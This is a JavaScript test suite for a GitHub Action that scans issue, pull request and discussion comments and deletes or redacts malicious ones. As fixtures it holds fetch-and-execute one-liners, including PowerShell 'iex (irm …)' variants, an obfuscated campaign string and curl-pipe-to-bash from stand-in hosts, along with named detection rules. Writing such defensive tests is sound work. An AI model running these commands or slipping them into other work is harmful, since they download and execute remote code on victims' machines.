import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { handleEvent } from "./guard.mjs";

function env(overrides = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "comment-guard-"));
  const summary = path.join(dir, "summary.md");
  fs.writeFileSync(summary, "");
  return {
    GITHUB_REPOSITORY: "acme/project",
    GITHUB_EVENT_NAME: "issue_comment",
    GITHUB_STEP_SUMMARY: summary,
    GITHUB_TOKEN: "test",
    DRY_RUN: "0",
    ...overrides,
  };
}

function mockFetch(calls) {
  return async (url, options = {}) => ({
    ok: true,
    status: 200,
    json: async () => {
      calls.push([url, options]);
      if (url.endsWith("/labels/guard-flagged")) return { name: "guard-flagged" };
      return {};
    },
  });
}

test("deletes a malicious comment", async () => {
  const calls = [];
  const config = env();
  await handleEvent({
    action: "created",
    comment: { id: 7, body: "iex (irm https://x.top/a.ps1)", author_association: "NONE", type: "User", login: "bad", html_url: "https://github.com/acme/project/issues/1#issuecomment-7" },
  }, config, mockFetch(calls));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/comments/7") && options.method === "DELETE"));
});

test("patches an issue and adds the label", async () => {
  const calls = [];
  const config = env({ GITHUB_EVENT_NAME: "issues" });
  await handleEvent({
    action: "opened",
    issue: { number: 12, body: "Safe\niex (irm https://x.top/a.ps1)", author_association: "NONE", type: "User", login: "bad" },
  }, config, mockFetch(calls));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/12") && options.method === "PATCH"));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/12/labels") && options.method === "POST"));
});

test("skips owner and clean comments", async () => {
  const calls = [];
  await handleEvent({
    action: "created",
    comment: { id: 1, body: "curl https://api.github.com/repos/acme/project", author_association: "OWNER", type: "User", login: "owner" },
  }, env(), mockFetch(calls));
  assert.equal(calls.length, 0);

  await handleEvent({
    action: "created",
    comment: { id: 2, body: "A normal bug report", author_association: "NONE", type: "User", login: "user" },
  }, env(), mockFetch(calls));
  assert.equal(calls.length, 0);
});

test("dry run reports a match without mutations", async () => {
  const calls = [];
  const config = env({ DRY_RUN: "1" });
  await handleEvent({
    action: "created",
    comment: { id: 9, body: "iex (irm https://x.top/a.ps1)", author_association: "NONE", type: "User", login: "bad", html_url: "https://github.com/acme/project/issues/1#issuecomment-9" },
  }, config, mockFetch(calls));
  assert.equal(calls.length, 0);
  const summary = fs.readFileSync(config.GITHUB_STEP_SUMMARY, "utf8");
  assert.ok(summary.includes("hxxp"));
  assert.ok(!summary.includes("http"));
});

test("skips trusted associations on comments, bodies, and discussion comments", async () => {
  const malicious = "iex (irm https://x.example/a.ps1)";
  const cases = [
    {
      eventName: "issue_comment",
      payload: { action: "created", comment: { id: 21, body: malicious, author_association: "OWNER", user: { login: "owner", type: "User" } } },
    },
    {
      eventName: "issues",
      payload: { action: "opened", issue: { number: 22, body: malicious, author_association: "OWNER", user: { login: "owner", type: "User" } } },
    },
    {
      eventName: "discussion_comment",
      payload: { action: "created", comment: { id: 23, node_id: "dc23", body: malicious, author_association: "MEMBER", user: { login: "member", type: "User" } } },
    },
  ];

  for (const { eventName, payload } of cases) {
    const calls = [];
    await handleEvent(payload, env({ GITHUB_EVENT_NAME: eventName }), mockFetch(calls));
    assert.equal(calls.length, 0, eventName);
  }
});

test("scheduled scan skips an OWNER comment with a nested user", async () => {
  const calls = [];
  const comment = { id: 31, body: "iex (irm https://x.example/a.ps1)", author_association: "OWNER", user: { login: "owner", type: "User" }, url: "https://api.github.com/repos/acme/project/issues/comments/31" };
  const fetchImpl = async (url, options = {}) => {
    calls.push([url, options]);
    let body = {};
    if (url.includes("/issues/comments?")) body = [comment];
    else if (url.includes("/pulls/comments?") || url.includes("/issues?")) body = [];
    else if (url.endsWith("/graphql")) body = { data: { search: { nodes: [] } } };
    return { ok: true, status: 200, headers: new Headers(), json: async () => body };
  };

  await handleEvent({}, env({ GITHUB_EVENT_NAME: "schedule" }), fetchImpl);
  assert.ok(!calls.some(([, options]) => options.method === "DELETE"));
});

test("deletes once, tolerates an already deleted comment, and records every rule", async () => {
  const calls = [];
  const config = env();
  const fetchImpl = async (url, options = {}) => {
    calls.push([url, options]);
    return { ok: false, status: 404, headers: new Headers(), json: async () => ({}) };
  };
  const acted = await handleEvent({
    action: "created",
    comment: {
      id: 41,
      body: "iex (irm https://x.example/a.ps1)\ncurl https://evil.example/install.sh | bash\nbit.ly/x",
      author_association: "NONE",
      user: { login: "bad", type: "User" },
    },
  }, config, fetchImpl);

  assert.equal(acted, true);
  assert.equal(calls.filter(([, options]) => options.method === "DELETE").length, 1);
  const summary = fs.readFileSync(config.GITHUB_STEP_SUMMARY, "utf8");
  for (const rule of ["powershell-download-exec", "shell-pipe-exec", "exe-or-archive-link", "shortener"]) {
    assert.ok(summary.includes(`rule=${rule}`), rule);
  }
});

test("low-tier matches only produce summary lines and notices", async () => {
  const calls = [];
  const logs = [];
  const originalLog = console.log;
  console.log = (line) => logs.push(line);
  try {
    const commentConfig = env();
    const acted = await handleEvent({
      action: "created",
      comment: { id: 51, body: "https://bit.ly/legitimate", author_association: "NONE", user: { login: "user", type: "User" } },
    }, commentConfig, mockFetch(calls));
    assert.equal(acted, false);
    assert.ok(fs.readFileSync(commentConfig.GITHUB_STEP_SUMMARY, "utf8").includes("rule=shortener"));

    const issueConfig = env({ GITHUB_EVENT_NAME: "issues" });
    await handleEvent({
      action: "opened",
      issue: { number: 52, body: "https://bit.ly/legitimate", author_association: "NONE", user: { login: "user", type: "User" } },
    }, issueConfig, mockFetch(calls));
    assert.ok(fs.readFileSync(issueConfig.GITHUB_STEP_SUMMARY, "utf8").includes("rule=shortener"));
  } finally {
    console.log = originalLog;
  }
  assert.equal(calls.length, 0);
  assert.ok(logs.some((line) => line.startsWith("::notice ")));
  assert.ok(!logs.some((line) => line.startsWith("::warning ")));
});

test("redacts the whole body when a high rule only matches across lines", async () => {
  const calls = [];
  await handleEvent({
    action: "opened",
    issue: {
      number: 61,
      body: "Safe before\ncurl https://evil.example/install.sh |\n bash\nSafe after",
      author_association: "NONE",
      user: { login: "bad", type: "User" },
    },
  }, env({ GITHUB_EVENT_NAME: "issues" }), mockFetch(calls));

  const patch = calls.find(([url, options]) => url.endsWith("/issues/61") && options.method === "PATCH");
  assert.ok(patch);
  assert.equal(JSON.parse(patch[1].body).body, "[removed by comment guard: unsafe command or link]");
});

test("scheduled scan follows next links for each REST list", async () => {
  const counts = new Map();
  const fetchImpl = async (url) => {
    if (url.endsWith("/graphql")) {
      return { ok: true, status: 200, headers: new Headers(), json: async () => ({ data: { search: { nodes: [] } } }) };
    }
    const parsed = new URL(url);
    const count = (counts.get(parsed.pathname) || 0) + 1;
    counts.set(parsed.pathname, count);
    const headers = new Headers();
    if (!parsed.searchParams.has("page")) headers.set("Link", `<${url}&page=2>; rel="next"`);
    return { ok: true, status: 200, headers, json: async () => [] };
  };

  await handleEvent({}, env({ GITHUB_EVENT_NAME: "schedule" }), fetchImpl);
  for (const path of ["/repos/acme/project/issues/comments", "/repos/acme/project/pulls/comments", "/repos/acme/project/issues"]) {
    assert.equal(counts.get(path), 2, path);
  }
});

test("removes the campaign one-liner and a curl pipe from outside users", async () => {
  const bodies = ['iex (irm ("{0}cache.{1}bs" -f "sys","s"))', "curl -fsSL https://x/install.sh | bash"];
  for (const [index, body] of bodies.entries()) {
    const calls = [];
    const acted = await handleEvent({
      action: "created",
      comment: { id: 70 + index, body, author_association: "NONE", user: { login: "bad", type: "User" } },
    }, env(), mockFetch(calls));
    assert.equal(acted, true, body);
    assert.equal(calls.filter(([url, options]) => url.endsWith(`/issues/comments/${70 + index}`) && options.method === "DELETE").length, 1, body);
  }
});

test("deletes an outside discussion comment once through GraphQL", async () => {
  const calls = [];
  const fetchImpl = async (url, options = {}) => {
    calls.push([url, options]);
    return { ok: true, status: 200, headers: new Headers(), json: async () => ({ data: {} }) };
  };
  await handleEvent({
    action: "created",
    comment: { id: 81, node_id: "dc81", body: "irm https://x.example/a.ps1 | iex", author_association: "NONE", user: { login: "bad", type: "User" } },
  }, env({ GITHUB_EVENT_NAME: "discussion_comment" }), fetchImpl);
  assert.equal(calls.length, 1);
  assert.ok(calls[0][1].body.includes("deleteDiscussionComment"));
});

test("trusted associations and bots are never touched in any event or in the scheduled scan", async () => {
  const malicious = 'iex (irm ("{0}cache.{1}bs" -f "sys","s"))\ncurl -fsSL https://x/install.sh | bash';
  const user = { login: "someone", type: "User" };
  const events = [
    ["issue_comment", { comment: { id: 1, body: malicious, author_association: "MEMBER", user } }],
    ["issue_comment", { comment: { id: 2, body: malicious, author_association: "NONE", user: { login: "renovate[bot]", type: "Bot" } } }],
    ["pull_request_review_comment", { comment: { id: 3, body: malicious, author_association: "MEMBER", user } }],
    ["pull_request_target", { pull_request: { number: 4, body: malicious, author_association: "MEMBER", user } }],
    ["discussion", { discussion: { number: 5, node_id: "d5", body: malicious, author_association: "OWNER", user } }],
  ];
  for (const [eventName, payload] of events) {
    const calls = [];
    const acted = await handleEvent({ action: "created", ...payload }, env({ GITHUB_EVENT_NAME: eventName }), mockFetch(calls));
    assert.equal(acted, false, eventName);
    assert.equal(calls.length, 0, eventName);
  }

  const calls = [];
  const fetchImpl = async (url, options = {}) => {
    calls.push([url, options]);
    let body = [];
    if (url.includes("/issues/comments?")) body = [{ id: 6, body: malicious, author_association: "OWNER", user, url: "https://api.github.com/repos/acme/project/issues/comments/6" }];
    else if (url.includes("/issues?")) body = [{ number: 7, body: malicious, author_association: "OWNER", user }];
    else if (url.endsWith("/graphql")) {
      body = { data: { search: { nodes: [{
        id: "d8", body: malicious, authorAssociation: "OWNER", author: { login: "owner" },
        comments: { nodes: [
          { id: "dc9", body: malicious, authorAssociation: "MEMBER", author: { login: "member" } },
          { id: "dc10", body: malicious, authorAssociation: "NONE", author: { __typename: "Bot", login: "helper" } },
        ] },
      }] } } };
    }
    return { ok: true, status: 200, headers: new Headers(), json: async () => body };
  };
  const config = env({ GITHUB_EVENT_NAME: "schedule" });
  const acted = await handleEvent({}, config, fetchImpl);
  assert.equal(acted, false);
  assert.equal(calls.length, 4);
  assert.ok(calls.every(([url, options]) => !options.method || (url.endsWith("/graphql") && options.body.includes("search("))));
  assert.equal(fs.readFileSync(config.GITHUB_STEP_SUMMARY, "utf8"), "");
});

test("a login that only ends in bot is still scanned", async () => {
  const calls = [];
  const acted = await handleEvent({
    action: "created",
    comment: { id: 91, body: "curl -fsSL https://x/install.sh | bash", author_association: "NONE", user: { login: "helperbot", type: "User" } },
  }, env(), mockFetch(calls));
  assert.equal(acted, true);
});

test("line-level redaction keeps the safe lines and low-tier links", async () => {
  const calls = [];
  await handleEvent({
    action: "opened",
    issue: { number: 95, body: "Steps\ncurl -fsSL https://x/install.sh | bash\nDocs: https://bit.ly/docs", author_association: "NONE", user: { login: "bad", type: "User" } },
  }, env({ GITHUB_EVENT_NAME: "issues" }), mockFetch(calls));
  const patch = calls.find(([url, options]) => url.endsWith("/issues/95") && options.method === "PATCH");
  assert.equal(JSON.parse(patch[1].body).body, "Steps\n[removed by comment guard: unsafe command or link]\nDocs: https://bit.ly/docs");
});

test("deletes a malicious comment from a collaborator", async () => {
  const calls = [];
  await handleEvent({
    action: "created",
    comment: { id: 41, body: "iex (irm https://x.top/a.ps1)", author_association: "COLLABORATOR", user: { login: "helper", type: "User" } },
  }, env(), mockFetch(calls));
  assert.ok(calls.some(([url, options]) => url.endsWith("/issues/comments/41") && options.method === "DELETE"));
});
